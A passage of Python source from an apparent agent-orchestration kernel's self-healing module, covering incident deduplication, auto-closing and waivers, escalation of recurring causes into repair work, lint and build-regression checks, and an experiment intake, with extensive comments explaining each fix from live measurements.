                "('open','blocked','waiting','needs_input')").fetchall()
            for row in rows:
                ref = row["title"][len("Incident: runs keep failing on "):].strip()
                if not ref:
                    continue
                target = self.wconn.execute("SELECT status FROM tasks WHERE id=?",
                                            (ref,)).fetchone()
                if target is None:
                    # The work is gone -- completed and collected, or deleted. Either way there is
                    # nothing left to fail, which is the same close.
                    status = "gone"
                else:
                    status = target["status"]
                    # `failed` IS NOT A CLOSE, AND THAT IS THE WHOLE CORRECTION. This sweep first read
                    # `status in vocab.TERMINAL`, which includes `failed` -- and the generator above
                    # DELIBERATELY opens an incident for a work that ended `failed` with two or more
                    # failed runs ("a command that fails every night ended its work `failed` and told
                    # nobody"). So the sweep closed 91 incidents at 04:15 and the generator re-opened
                    # 84 of them at 04:42, because the work was still `failed` and still met its own
                    # condition. Closing an incident whose cause the generator keeps re-finding is not
                    # a repair, it is a loop -- and it made the board WORSE, not better.
                    #
                    # A work that ended `failed` is a record someone must read; a work that ended
                    # `done` or `cancelled`, or is gone, is a condition that no longer exists. Only
                    # the second kind is this sweep's to close.
                    if status == "failed" or status not in vocab.TERMINAL:
                        continue
                self.work._finish(self.work.get(row["id"]), "done",
                                  f"the work {ref} is {status}; no run is left to fail",
                                  actor="kernel")
                self.auth._put_raw(
                    f"incident:{row['id']}:waived",
                    f"the work {ref} this incident named is {status}, so no run is left to fail and "
                    f"there is no live condition to guard. This close was made by the kernel's "
                    f"incident sweep; the task itself is the re-check, and a guard would fire "
                    f"forever on a closed work"[:400])
                out.append({"incident": row["id"], "title": row["title"], "closed": True})
        return out

    def _doctor_guard_exists(self, check: str) -> str | None:
        """G3: the doctor check's own `[checks.class]` entry, if the Chair declared one. A guard's
        `cmd` is a check-class NAME, not a shell command -- `_guard_triggers` resolves it through
        `[checks.class]` -- so returning a doctor check's name is only honest when that name is
        a declared class. Otherwise None, and the sweep records a waiver instead of inventing a
        guard that would fail as "[checks.class.X] no longer exists"."""
        classes = (self.config.get("checks") or {}).get("class") or {}
        if check in classes:
            return check
        # A declared doctor-check guard: the Chair can author `[checks.class.doctor-<check>]`
        # for the checks that carry a command. We do not create it here -- this returns only
        # what exists.
        return None

    def _waive_unguarded_closes(self) -> list[dict]:
        """Record the waiver a doctor incident closed by hand never got.

        The close sweep leaves every close it makes either a registered guard or a recorded
        waiver. An incident a PERSON closed leaves neither, so doctor's `incident.guard` warns
        on it forever, and the warning names a command the Chair must run by hand — five times,
        for closes this mechanism had made correctly every other time. Measured live on
        2026-11-06: five such incidents (`isolation.off`, `isolation.runner`,
        `isolation.reach`, `isolation.broker`, `schedule.nowake`), all closed on 2026-10-26/27,
        all still warning.

        The re-check genuinely exists for a doctor incident — the check that just reported
        clean — which is the same reason the close sweep records a waiver when no
        `[checks.class]` names one. So the same waiver is recorded here, and only for the
        population this mechanism opened: an incident the Chair wrote by hand is the Chair's
        to waive (`holon incident waive`), not the kernel's to wave.
        """
        out = []
        with write_txn(self.wconn):
            for row in self.wconn.execute(
                    "SELECT id, title FROM tasks WHERE stage IS NULL AND source='kernel' AND status='done' AND "
                    "task_class='incident' AND title LIKE 'Incident: doctor reports %'").fetchall():
                if self.wconn.execute("SELECT 1 FROM guards WHERE work_id=?", (row["id"],)).fetchone():
                    continue
                if self.auth._get(f"incident:{row['id']}:waived"):
                    continue
                check = row["title"][len("Incident: doctor reports "):]
                self.auth._put_raw(f"incident:{row['id']}:waived",
                                   f"the doctor check `{check}` has no `[checks.class]` entry, so no "
                                   f"command-decidable guard can be registered for it; `holon doctor` itself is "
                                   f"the re-check, and this incident was closed without one (the waiver is "
                                   f"recorded by the kernel's own sweep)"[:400])
                out.append({"incident": row["id"], "title": row["title"], "waived": True})
        return out

    def incident_key(self, title: str) -> str:
        """The identity of an incident's CAUSE, for the dedupe check (2026-11-14).

        `_incident_open` compared titles byte for byte, so anything that changed the wording opened
        a second incident for a cause that already had one. Measured on the live instance: every
        large cluster was exactly doubled -- 415 `Incident: runs keep failing on X` beside 415
        `research: Incident: runs keep failing on X` for the same job, 406 beside 406, 124 beside
        124. A department prefix is a routing label, not a different cause, and so is the kind
        label `Incident: `. Key on what is left.

        This is the dedupe key only. The stored title is unchanged: it is what the Chair reads, and
        the prefix is how the board groups an incident under its department.
        """
        k = (title or "").strip()
        # a leading single-token slug ("research: ", "isolation.secrets: ") is a routing label; a
        # head with a space in it is part of the sentence and stays. The slug comes first, because
        # the kind label can sit behind it ("research: Incident: runs keep failing on X").
        head, sep, rest = k.partition(": ")
        if sep and head and " " not in head:
            k = rest
        for label in ("Incident: ",):
            while k.startswith(label):
                k = k[len(label):]
        return " ".join(k.split()).lower()

    def _incident_open(self, title: str) -> bool:
        """One open incident per CAUSE. The key is normalised (`incident_key`): an exact title
        match let a prefix change double the stream, which the live instance still shows in its
        history -- 415 incidents under one title and 415 under the same title with `research: `
        in front."""
        key = self.incident_key(title)
        live = ("blocked", "open", "waiting", "needs_input")
        for row in self.wconn.execute("SELECT title FROM tasks WHERE "
                                      "task_class='incident' AND status IN (?, ?, ?, ?)", live):
            if self.incident_key(row["title"]) == key:
                return True
        return False

    def _incident_open_title(self, title: str) -> bool:
        return bool(self.wconn.execute("SELECT 1 FROM tasks WHERE stage IS NULL AND title=? AND status IN "
                                       "('blocked','open','waiting','needs_input')", (title,)).fetchone())

    def _resolve_failure_incidents(self) -> list[dict]:
        """Close a "runs keep failing on <task>" incident whose task stopped failing.

        The doctor incidents close when their check reports clean (`_resolve_incidents`); a
        run-failure incident is a different title population and had no such rule, so the live
        board on 2026-11-06 carried **eight** of them open, three of them naming tasks whose
        research stage had already finished. An incident a run recovered stays open, nobody
        reads it, and the next real one arrives beside a pile of closed-but-open ones — the
        same lie `_resolve_incidents` records, one layer over.

        The rule names its trigger: the incident closes when the stage it names has RECOVERED —
        its last run did not fail or expire, or the stage itself is finished. A stage that is
        still failing has a failed run as its latest one and keeps its incident. (The first
        draft asked instead whether any run had failed SINCE the incident opened, which closed
        every incident the moment it was opened — the failures that opened it all came before.
        A rule that closes an incident at birth is not a rule.) It goes through `Work._set`, so
        the close is hash-chained like every other status change (law 4).
        """
        out = []
        with write_txn(self.wconn):
            rows = self.wconn.execute(
                "SELECT id, title, created_at FROM tasks WHERE source='kernel' AND "
                "task_class='incident' AND title LIKE 'Incident: runs keep%' AND status IN "
                "('open','blocked','waiting','needs_input')").fetchall()
            for row in rows:
                ref = (re.findall(r"runs keep (?:failing|dying) on (\S+)", row["title"]) or [None])[0]
                if not ref:
                    continue
                # The title names the JOB that keeps failing (an older title named the stage;
                # the stage's parent is the job, so both are read the same way). The job
                # recovers when its latest live stage's last run is not a failure.
                job = self._incident_job(ref)
                recovered = True if job is None else not self._incident_still_failing(job)
                if not recovered:
                    continue
                self.work._finish(self.work.get(row["id"]), "done", "the stage that was failing recovered",
                                  actor="kernel")
                out.append({"incident": row["id"], "title": row["title"], "closed": True})
        return out

    def _incident(self, title: str, intent: str) -> dict | None:
        dept = self.config["healing"]["incident_dept"]
        try:
            self.org.dept(dept)
        except LookupError:
            dept = EXECUTIVE
        # THE DEDUPE CHECK AND THE INSERT MUST BE ONE TRANSACTION. `_incident_open` reads, then
        # `add_work` writes, and between them another process can do the same thing: two writers
        # both see no open incident for a cause and both open one. MEASURED LIVE 2026-11-24: every
        # doctor run that found `code.dirty` on 2026-11-23 opened TWO incidents, 7-21 ms apart --
        # `Incident: doctor reports code.dirty` and `research: Incident: doctor reports code.dirty`
        # -- four times that day. `incident_key` already normalises the two titles to one key, so
        # this was not a wording drift; it was a race.
        #
        # `write_txn` is BEGIN IMMEDIATE, so the second writer blocks until the first has
        # committed and then sees its row. That is the whole fix: the read and the write share one
        # lock, which is what `write_txn`'s own docstring says it is for.
        with write_txn(self.wconn):
            if self._incident_open(title):
                return None
            # `_add_work`, not `add_work`: the public one opens its own transaction and nesting it
            # inside this one raises "cannot start a transaction within a transaction". The
            # private one is the same body without the wrapper, and the wrapper is what this
            # method is now supplying.
            w = self.work._add_work(title, intent, dept=dept, source="kernel", requested_by="kernel",
                                    priority=1, task_class="incident",
                                    acceptance="the cause is fixed and the failing path works again")
        return {"incident": w["id"], "title": title}

    @staticmethod
    def _like_literal(text: str) -> str:
        """`text` for a LIKE comparison, with its own wildcards escaped.

        The recurring-finding marker is matched inside free text written by the kernel, and a cause
        whose title contains `%` or `_` would otherwise match every repair ever opened.
        """
        return text.replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_")

    def _recurring_findings(self) -> list[dict]:
        """The Agape -> Eros edge (item #4 of docs/design/2026-11-18-the-two-drives-in-tandem.md).

        An integrity finding opened an incident; the incident closed when the symptom went away; and
        nothing structural was learned. So the same cause came back, opened another incident, and
        closed again -- each cycle buying a body to say the same thing, which is the exact waste the
        breach path was already fixed for, one level down.

        When one CAUSE has opened `incident_repeat_threshold` incidents, the recurrence is no longer
        news about a task: it is evidence that nothing in the system changes when this happens. So the
        third occurrence opens repair work instead of a fourth incident.

        **WHAT THIS IS NOT.** It was labelled "the Agape -> Eros edge" (item #4 of
        `docs/design/2026-11-18-the-two-drives-in-tandem.md`), and the label was wrong. That record's
        own verb table (line 62) puts `repair` under **Agape** -- audit, quarantine, supersede, expire,
        prune, repair -- while Eros owns vary, assay, graft, promote, rollback. This loop opens
        `task_class='repair'` on the `repair` stage, so it stays inside Agape: it is a recurrence
        breaker, and a good one, but no act of creation happens here and nothing is added to Eros's
        ledger. Measured by a fresh-context review, 2026-11-19, which read the table rather than the
        label; see `research/audits/context-pack-2026-11-19-round2-aos/ROUND-REVIEW.md` V4.

        Whether the edge should instead open a `variation` (a Differentia row with an Assay) is a
        design decision, not a comment fix, and it is filed for the operator rather than taken here:
        re-pointing the queue changes what the loop creates and what the ledger measures.

        Deduped on the cause itself: a repair whose intent carries this cause's marker is not opened
        twice, and the marker is matched with its wildcards escaped so a `%` in a title cannot match
        every repair in the department.
        """
        threshold = int(self.config["healing"].get("incident_repeat_threshold", 3) or 0)
        if threshold <= 0:
            return []
        live = ("blocked", "open", "waiting", "needs_input")
        by_cause: dict[str, list[dict]] = {}
        for row in self.wconn.execute(
                "SELECT id, title, dept_id, created_at, status FROM tasks WHERE stage IS NULL "
                "AND task_class='incident' ORDER BY created_at"):
            by_cause.setdefault(self.incident_key(row["title"]), []).append(dict(row))
        out = []
        for key, rows in by_cause.items():
            if len(rows) < threshold:
                continue
            # AN ESCALATION MUST NOT BE BLOCKED BY THE CONDITION IT EXISTS TO FOLLOW.
            # THE DEFECT, MEASURED LIVE 2026-11-23: this list holds every incident for the cause,
            # INCLUDING the live one that pushed it over the threshold -- so the guard below ("a
            # live incident exists, so the recurrence has been reported") refused the escalation for
            # exactly the causes that had earned one. 7 causes sat at 3+ closed incidents with a live
            # 8th, each silently refused, and the run-failure generator kept re-opening for jobs whose
            # last failure was ELEVEN DAYS ago: 60 of the instance's 84 open run-failure incidents
            # rested on a failure older than a week, while the mechanism meant to break the cycle
            # refused to fire because the cycle was still running.
            #
            # The threshold loop below (`each cycle buying a body to say the same thing`) is the whole
            # purpose of this method: the live incident is not a reason to stay quiet, it is the
            # evidence that nothing changed last time.
            #
            # What replaces it: a cause escalates when it has enough PRIOR incidents, so only the
            # already-closed ones are counted and a live one is neither counted nor blocking.
            closed = [r for r in rows if r["status"] not in live]
            if len(closed) < threshold:
                continue
            # AND THE LIVE INCIDENT IS SUPERSEDED, NOT A BAR. This is the second half of the same
            # fix: `_incident_open` answers "is this cause already reported", and for a cause past
            # its threshold the answer must not be a reason to keep reporting it as a fresh
            # incident. The escalation IS the report, one level up.
            if self._incident_open(rows[-1]["title"]) and len(closed) < threshold:
                continue
            marker = f"recurring cause: {key}"
            pending = self.wconn.execute(
                "SELECT 1 FROM tasks WHERE stage IS NULL AND task_class='repair' "
                "AND status IN (?, ?, ?, ?) AND intent LIKE ? ESCAPE '\\'",
                [*live, f"%{self._like_literal(marker)}%"]).fetchone()
            if pending:
                continue
            dept = rows[-1]["dept_id"] or EXECUTIVE
            # SUPERSEDE THE LIVE INCIDENT. Opening repair work beside an open incident for the same
            # cause would leave the operator two live items for one problem -- the recurrence is the
            # SAME cause reported twice, at two levels. Closing it says so, and says where it went.
            for _r in rows:
                if _r["status"] in live:
                    self.work._set(_r["id"], "cancelled",
                                   f"superseded: this cause has opened {len(closed)} incidents; the "
                                   f"recurrence is now repair work, not a fresh incident", "kernel")
            # A RECURRING FINDING MUST NOT OPEN A STAGE ITS OWN DEPARTMENT CANNOT PERFORM.
            # MEASURED LIVE 2026-11-23: the department is inherited from the incidents, and the
            # incidents inherit it from `healing.incident_dept` -- `"executive"`, whose bylaws
            # declare a `charter` slot holding `steward`, the only role that reaches `repair`. That
            # slot was EMPTY (Ava head+planner, Uma researcher, Vik verifier), so this generator
            # added a `repair` stage inside the only department that could not perform one: 23 of
            # them, all `task_class='repair'`, all `ready`, none claimable.
            #
            # Nothing refused, because both the config value and the department validated.
            # `lint`'s `pack_names` resolves the VALUE to a real department (that is how the old
            # `"it"` default was caught), but a name that resolves is not a target that works --
            # it cannot ask whether the department can staff the stage.
            #
            # So the work still opens -- silence would be worse, and the clause this serves is
            # "every refusal explained" -- but its intent NAMES THE MISSING SLOT, so the finding
            # carries its own remedy instead of waiting for someone to re-derive this.
            _st = None
            try:
                _st = self.org.staffing(dept)
            except Exception:
                pass                       # a department we cannot read is not one we second-guess
            # FILLED slots only. A slot DECLARES its roles whether or not anyone holds them, so
            # unioning every slot's roles answers "could this department do it if fully staffed" --
            # which is the question that let all 23 through. `staffing()` already computes `ok` per
            # slot; the reach is what the department can do TODAY.
            _reach: set[str] = set()
            for _slot in (_st or {}).get("slots", []):
                if not _slot.get("ok"):
                    continue
                for _role in _slot.get("roles", []):
                    _reach |= set(vocab.ROLE_STAGES.get(_role, ()))
            _note = "" if not _st or "repair" in _reach else (
                f" NOBODY IN {self.org.dept(dept)['slug'].upper()} CAN PERFORM 'repair': its profile "
                f"declares no filled `steward` slot, so this stage has no claimant and will wait. "
                f"Fill it (`holon hr hire` / `holon hr reassign --roles steward`), or re-point "
                f"[healing] incident_dept at a department that has one.")
            with write_txn(self.wconn):
                w = self.work._add_work(
                    f"Recurring finding: {rows[-1]['title'][:120]}",
                    f"This cause has opened {len(rows)} incidents. Each one closed when the symptom "
                    f"went away and nothing structural changed, so it came back.\n"
                    f"{marker}\n{_note}\n"
                    "Find what should change so it stops recurring: a rule, a check, a brief line, a "
                    "guard -- something that makes the next occurrence impossible rather than "
                    "explained again.",
                    dept=dept, source="kernel", requested_by="kernel", task_class="repair", expand=False)
                self.work._add_stage(w, "repair", [])
            out.append({"recurring_finding": w["id"], "cause": key, "occurrences": len(rows),
                        "dept": self.org.dept(dept)["slug"] if dept else None})
        return out

    # ── the Branch E intake: stated shortfalls, and the experiments opened against them ──
    def _evolution_intake(self) -> list[dict]:
        """Item #5 of docs/design/2026-11-18-the-two-drives-in-tandem.md: Eros's intake.

        `_recurring_findings` is the Agape -> Eros edge -- an integrity finding that keeps recurring
        becomes work. This is the other drive's front door. It reads the shortfalls the organization
        has ALREADY stated (a metric breach, a repeated manual workaround, a proposal a body routed
        to its steward, an objective that has stopped moving), records them in the variation ledger
        so that "stated, and nobody experimented against it" is a NUMBER rather than an impression,
        and opens an experiment against the ones that have none.

        THREE RULES, and each is a cost decision rather than a judgement call:

          It does not open a second remediation. A department with a live `repair`, `retro` or
          `incident` work already has somebody looking at its deficiencies; a second body is the
          duplicate `_department_retros` was fixed for. Exploration happens where repair load is LOW
          -- which is the arbiter's rule from §4.1 written as a predicate rather than as a budget.

          It does not re-open on unchanged evidence. A shortfall is experimented against once. A
          LATER experiment needs `[cadence] evolution_retry_days`, which is 0 (off) by default: the
          machinery ships and the Chair names the number, the same convention every retention window
          in this repo uses. Until it is set, a shortfall with one failed experiment stays
          experimented, and the promotion gate keeps refusing for the honest reason -- not enough
          independent successes -- rather than for a structural one.

          It adopts, it does not invent. The dimension and the surface come from the steward's own
          repair actions: `contract.py` gives a repair's action `dimension` and `surface` so that
          "every proposal names the dimension it opens and the surface it will add" is a FIELD rather
          than a hope. A repair that names neither produces no variation, which is a real outcome.

        Then the terminal step: every variation whose experiment has closed and that nobody has
        measured gets an Assay over `metrics()`' own numbers, in the windows either side of the
        experiment. A variation whose after window has too few samples is recorded INCOMPLETE and
        re-measured once its window fills; until then the first gate refuses to retain it and says
        which side was short.
        """
        from holon.execution import variation

        # A cadence, not a per-tick run, for the reason `_lint_health` gives: a loop whose whole
        # twenty-pack rubric ran on every heartbeat cost 34s -> over ten minutes, and the suite is
        # how that was found. The intake's sources cost a `metrics()` pass per department, which
        # `_department_retros` already pays on every tick.
        every = int(self.config["cadence"].get("evolution_intake_every_min", 60) or 0)
        last = self._setting("intake_ts")
        if not every or (last and last > (datetime.now(timezone.utc) - timedelta(minutes=every))
                         .strftime("%Y-%m-%dT%H:%M:%S.%fZ")):
            return []
        got = variation.collect(self)
        # THE STAMP GOES DOWN AFTER THE RECORDS, NOT BEFORE THEM. It was written here, between
        # `collect()` and `record()`, so a `record` that raised -- it refuses a shortfall with no
        # key or statement -- left the stamp already committed and the WHOLE intake was skipped for
        # `evolution_intake_every_min`: the stated shortfall was never recorded and the ledger read
        # as "nothing new was stated". `_backup` had the same shape (round 278); this is the other
        # one. And the records share ONE transaction rather than one each, which at the assumed
        # load was ~600 write transactions per run.
        rows = []
        with write_txn(self.wconn):
            for s in got["shortfalls"]:
                rows.append(variation.record(self, s))
            # AND TAKE AWAY WHAT NO SOURCE STATES. The intake only ever ADDED, so the table was a
            # snapshot of every shortfall ever seen: MEASURED LIVE 2026-11-26, the ledger held 582
            # rows written in a single 2026-11-18 burst (the cadence has been off since -- it is the
            # only one in BYLAWS §6 that is), while the intake's own readers, run against the same
            # live instance, said 862 -- and disagreed in BOTH directions. 390 rows no reader stated
            # any more (380 of the 386 proposal rows are ALREADY ACKED: the body answered and the
            # row still says the gap is open), and 651 rows the readers state that were never
            # recorded. Two of the six sources had never once produced a row. The Chair reading
            # `holon status` saw a number composed mostly of work that already happened.
            #
            # A RETIRED SHORTFALL IS NOT DELETED. It leaves `open` -- which is what
            # `unexperimented` counts -- and keeps its history. A shortfall that already carries an
            # EXPERIMENT is left alone entirely: an experiment is fact, and the reconciliation must
            # not erase it by retiring the row around it. The reconciliation runs in the same
            # transaction as the records, so a crash leaves the ledger exactly as it was.
            stated = {s["key"] for s in got["shortfalls"]}
            for old in variation.shortfalls(self, state=vocab.SHORTFALL_OPEN):
                if old["key"] in stated:
                    continue
                if self.wconn.execute("SELECT 1 FROM differentia WHERE shortfall=? LIMIT 1",
                                      (old["key"],)).fetchone():
                    continue
                self.wconn.execute("UPDATE shortfalls SET state=? WHERE key=?",
                                   (vocab.SHORTFALL_RETIRED, old["key"]))
            self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('intake_ts', ?)", (now(),))
        adopted = [self._adopt_variations(r) for r in rows]
        opened = [self._open_experiment(r) for r in rows if self._experiment_due(r)]
        assayed = [variation.assay(self, t["id"]) for t in variation.trials(self)
                   if variation.assay_due(self, t)]
        if not (opened or assayed or any(adopted)):
            return []
        return [{"evolution_intake": {
            "stated": len(rows), "opened": [w["id"] for w in opened if w],
            "variations": [v["id"] for vs in adopted for v in vs],
            "assayed": [a["id"] for a in assayed], "unmeasured": got["unmeasured"]}}]

    def _repair_in_flight(self, row: dict) -> bool:
        """Whether this shortfall's department already has somebody remediating it.

        The predicate behind "exploration happens where repair load is low". One query, answered
        from the queue the other loops write to, so the intake cannot become a second source of
        duplicate repair work.
        """
        live = ("blocked", "open", "waiting", "needs_input")
        dept = row.get("dept_id")
        if not dept:
            return False
        marks = ",".join("?" * len(live))
        return self.wconn.execute(
            f"SELECT 1 FROM tasks WHERE dept_id=? AND status IN ({marks}) AND task_class IN "
            f"('repair','retro','incident') LIMIT 1", [dept, *live]).fetchone() is not None

    def _experiment_due(self, row: dict) -> bool:
        """Whether an experiment should be opened against this shortfall now.

        Four refusals, in order: it is retired; the department already has repair in flight; the
        experiment already opened against it has not reported yet; or it has been experimented
        against and `[cadence] evolution_retry_days` is 0 (the default), which is the honest answer
        -- one experiment per shortfall until the operator says a shortfall is worth retrying.
        """
        from holon.execution import variation

        if row["state"] == vocab.SHORTFALL_RETIRED or self._repair_in_flight(row):
            return False
        trials = variation.trials(self, row["key"])
        live = row.get("work_id") and (self.work.get(row["work_id"]) or {}).get("status") \
            not in vocab.TERMINAL
        if not trials:
            return not live
        if any(t["state"] in (vocab.DIFFERENTIA_RETAINED, vocab.DIFFERENTIA_GRAFTED) for t in trials):
            return False                           # it worked: nothing to retry
        retry = int(self.config["cadence"].get("evolution_retry_days", 0) or 0)
        if retry <= 0 or live:
            return False
        closed = [t["closed_at"] for t in trials if t["closed_at"]]
        if not closed:
            return False
        cutoff = _since_days(retry)
        return max(closed) < cutoff

    def _open_experiment(self, row: dict) -> dict | None:
        """Open the repair work that will try something against a stated shortfall.

        The work's intent carries the shortfall's marker, so the intake can recognise the experiment
        it opened when the body reports; the dimension and the surface are the body's to name, in
        the actions the contract gives it for exactly that.
        """
        from holon.execution import variation

        dept = row.get("dept_id")
        if not dept:
            return None                     # a shortfall with no department has no queue to open in
        marker = f"{variation.MARKER}{row['key']}"
        with write_txn(self.wconn):
            w = self.work._add_work(
                f"Experiment: {row['statement'][:120]}",
                f"A stated shortfall has no experiment against it.\n{marker}\n{row['statement']}\n"
                "Try ONE thing against it, and name in each action the dimension it opens and the "
                "surface it will add: the ledger records what was tried, and the assay measures this "
                "department's own numbers before and after.",
                dept=dept, source="kernel", requested_by="kernel", task_class="repair", expand=False)
            self.work._add_stage(w, "repair", [])
        variation.link_experiment(self, row["key"], w["id"])
        return self.work.get(w["id"])

    def _adopt_variations(self, row: dict) -> list[dict]:
        """Turn a closed experiment's actions into variations -- the Differentia's rows.

        Each action that names a `dimension` and a `surface` becomes one variation, with the
        experiment work it came from and what that work cost. An action that names neither is
        ordinary remediation and produces no variation, which is the honest answer rather than a
        guessed dimension.
        """
        from holon.execution import variation

        work = self.work.get(row["work_id"]) if row.get("work_id") else None
        if work is None or work["status"] not in vocab.TERMINAL:
            return []
        seen = {(t["work_id"], t["dimension"], t["surface"])
                for t in variation.trials(self, row["key"])}
        out = []
        for action in self._repair_actions(work["id"]):
            if not (action.get("dimension") and action.get("surface")):
                continue
            if (work["id"], action["dimension"], action["surface"]) in seen:
                continue
            seen.add((work["id"], action["dimension"], action["surface"]))
            t = variation.open_trial(self, row["key"], dimension=action["dimension"],
                                     surface=action["surface"], work_id=work["id"])
            cost = variation.trial_cost(self, work["id"])
            variation.close_trial(self, t["id"], runs=cost["runs"], tokens=cost["tokens"],
                                  cost=cost["cost"])
            out.append(variation.get_trial(self, t["id"]))
        return out

    def _repair_actions(self, work_id: str) -> list[dict]:
        """The actions on a repair's finished stage, as the body wrote them."""
        done = self.work.stages(work_id, "repair", "done")
        if not done:
            return []
        out = self.work.output(done[-1]["id"])
        body = (out or {}).get("body") or {}
        return [a for a in (body.get("actions") or []) if isinstance(a, dict)]

    def _lint_health(self) -> list[dict]:
        """G2: run the rubric on the heartbeat and open one incident per failing RULE.

        `holon lint` is this repo's own law and nothing ran it on a cadence -- it was a gate a human
        or CI remembered to invoke, which is not a sensor. The cost is measured, not hypothetical:
        this session shipped a migration the vocabulary did not declare, a ledger row naming a test
        that did not exist, and a config key with no BYLAWS row, and the heartbeat ran clean through
        all three because nothing was looking at the tree.

        One incident per rule rather than per finding, because the incident dedupe is keyed on a
        normalised title and a rule with forty findings is one cause with one owner. Warnings are
        not errors and open nothing.

        Contained by `triggers()` like every other loop: a rubric that raises -- a broken pack, an
        unreadable file -- costs its own line and never the tick.
        """
        from holon.integrity import lint as lint_mod

        # The SAME cadence shape as `_doctor`: a timestamp in settings, not a per-tick run. The first
        # cut of this loop computed `every` and then ignored it, so the whole twenty-pack rubric ran
        # on every heartbeat -- and on every test that ticks, which is how the suite found it (34s ->
        # over ten minutes). A cadence key that is not honoured as a cadence is worse than none.
        every = int(self.config["healing"].get("lint_every_min", 30) or 0)
        last = self._setting("lint_ts")
        if not every or (last and last > (datetime.now(timezone.utc) - timedelta(minutes=every))
                         .strftime("%Y-%m-%dT%H:%M:%S.%fZ")):
            return []
        from holon.integrity import lint as lint_mod
        try:
            found = [f for f in lint_mod.run(self) if f.get("severity") == "error"]
        except Exception as e:      # the rubric itself failed: say so once, and carry on
            if not self._incident_open(f"Incident: the rubric could not run ({type(e).__name__})"):
                self._incident(f"Incident: the rubric could not run ({type(e).__name__})",
                               f"`holon lint` raised, so the tree is unchecked rather than clean.\n{e}")
            return []
        with write_txn(self.wconn):
            self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('lint_ts', ?)", (now(),))
        by_rule: dict[str, list[dict]] = {}
        for f in found:
            by_rule.setdefault(f["rule"], []).append(f)
        out = []
        for rule, rows in sorted(by_rule.items()):
            title = f"Incident: the rubric fails {rule}"
            if self._incident_open(title):
                continue
            detail = "; ".join(f"{r['where']}: {r['message']}" for r in rows[:5])
            self._incident(title, f"{len(rows)} finding(s) from `holon lint`, rule {rule}.\n{detail}")
            out.append({"lint": rule, "errors": len(rows), "rules": [rule]})
        return out

    def _build_regression(self) -> list[dict]:
        """H10: the rubric judge's pass rate groups by harness build; when the latest build's is materially
        below the previous build's (both with enough judgments), incident work opens — a regressed build
        is visible from judgments alone, before anyone reads the runs."""
        h = self.config["healing"]
        samples, drop = int(h["build_regression_samples"]), float(h["build_regression_drop"])
        out = []
        if not samples or drop <= 0:
            return out
        by_dept: dict[str, list[dict]] = {}
        for r in self.wconn.execute(
                "SELECT t.dept_id AS dept, j.build, count(*) AS n, avg(j.passed) AS rate, max(j.created_at) AS last "
                "FROM judgments j JOIN tasks t ON t.id=j.work_id WHERE j.build IS NOT NULL "
                "GROUP BY t.dept_id, j.build ORDER BY last").fetchall():
            by_dept.setdefault(r["dept"], []).append(dict(r))
        for dept, builds in by_dept.items():
            if len(builds) < 2 or builds[-1]["build"] == builds[-2]["build"]:
                continue
            prev, new = builds[-2], builds[-1]
            if min(prev["n"], new["n"]) < samples or new["rate"] >= prev["rate"] - drop:
                continue
            where = self._dept_slug(dept) or "the organization"
            r = self._incident(f"Incident: harness build regressed ({new['build']})",
                               f"The rubric judge's pass rate on {where} dropped from {prev['rate']:.0%} on build "
                               f"{prev['build']} to {new['rate']:.0%} on build {new['build']} ({new['n']} judgments). "
                               "The build changed and the work got worse: find what the new build does "
                               "differently (result.usage.build names it on every run), fix or roll back the body, "
                               "and let the department verify a result before closing this.")
            if r:
                out.append(r)
        return out

    def _inside_an_incident(self, task_id: str) -> bool:
        """Is this stage part of an incident's own research?

        The recursion, measured on the live instance on 2026-11-06: **~70 incident research
        stages, most of them carrying 10 or 11 failed runs**, and a chain of incidents in which
        every incident was the previous one's research. A failing stage opens an incident; that
        incident's research stage fails; it opens another; and the backoff never engages, because
        the backoff is per TASK and every link in the chain is a NEW task with zero failures.
        The chain is why 274 bodies went to incident research in six days (2026-10-26..31) on
        four underlying causes.

        The first incident in the chain is the one to fix. A stage inside an incident is that
        incident's research, and the second incident is the same cause wearing another title —
        so it is not opened. The backoff then does its work on the one stage that is failing.
        """
        row = self.wconn.execute(
            "SELECT p.task_class FROM tasks t JOIN tasks p ON p.id=t.parent_id WHERE t.id=?",
            (task_id,)).fetchone()
        return bool(row and row["task_class"] == "incident")

    def _incident_job(self, ref: str) -> str | None:
        """The JOB a task id belongs to: a stage's parent, or the work itself.

        An incident is about a job -- the thing an operator goes and fixes. A retry is a NEW
        stage, so an incident whose title named a stage opened a NEW incident on every retry,
        because the title changed and the dedupe never matched: measured live (2026-11-13),
        **837 incident works from 86 distinct titles**, 222 of them naming the same task, and
        411 of the organisation's 530 body sessions were spent re-investigating one cause. The
        title names the job, which does not change.
        """
        row = self.wconn.execute("SELECT id, stage, parent_id FROM tasks WHERE id=?", (ref,)).fetchone()
        if row is None:
            return None
        return row["parent_id"] if row["stage"] else row["id"]

    def _incident_still_failing(self, job_id: str) -> bool:
        """Is the job still failing? Its latest live stage's last SETTLED run is what answers.

        A run that is still `running` is not evidence of anything: it is the next attempt, and the
        failures that opened the incident are all still on the board. Reading it as "not failing"
        closed an incident for a job in a failure loop -- measured live (2026-11-13): **406
        incidents with one title, created about one per heartbeat over 21 hours**, each closed
        within seconds of opening because the job's latest run was a live one. A rule that closes
        an incident for a job that is still failing is a rule that reopens it on the next tick.

        A stage that is `done` or `cancelled` cannot fail again and is skipped; a stage that is
        `failed` means the job gave up on it, so the path is still broken and the incident stays
        open. A job with no live stage left has recovered.
        """
        for s in self.wconn.execute(
                "SELECT id, status FROM tasks WHERE parent_id=? AND stage IS NOT NULL "
                "ORDER BY created_at DESC, rowid DESC", (job_id,)).fetchall():
            if s["status"] in ("done", "cancelled"):
                continue
            if s["status"] == "failed":
                return True
            last = self.wconn.execute(
                "SELECT status FROM runs WHERE task_id=? AND status<>'running' "
                "ORDER BY started_at DESC, rowid DESC LIMIT 1", (s["id"],)).fetchone()
            return bool(last and last["status"] in ("failed", "timeout"))
        return False

    def _incidents(self, swept: list[dict]) -> list[dict]:
        h = self.config["healing"]
        out = []
        for s in swept:
            n = self.wconn.execute("SELECT count(*) FROM runs WHERE task_id=? AND status='timeout'",
                                   (s["task"],)).fetchone()[0]
            if n >= int(h["lease_expiries_for_incident"]):
                if self._inside_an_incident(s["task"]):
                    continue
                job = self._incident_job(s["task"])
                if not job:
                    continue
                r = self._incident(f"Incident: runs keep dying on {job}",
                                   f"{n} runs of the {s['stage']} stage {s['task']} expired their lease (last employee "
                                   f"{s['employee']}). Find why the harness run dies and fix it.")
                if r:
                    out.append(r)
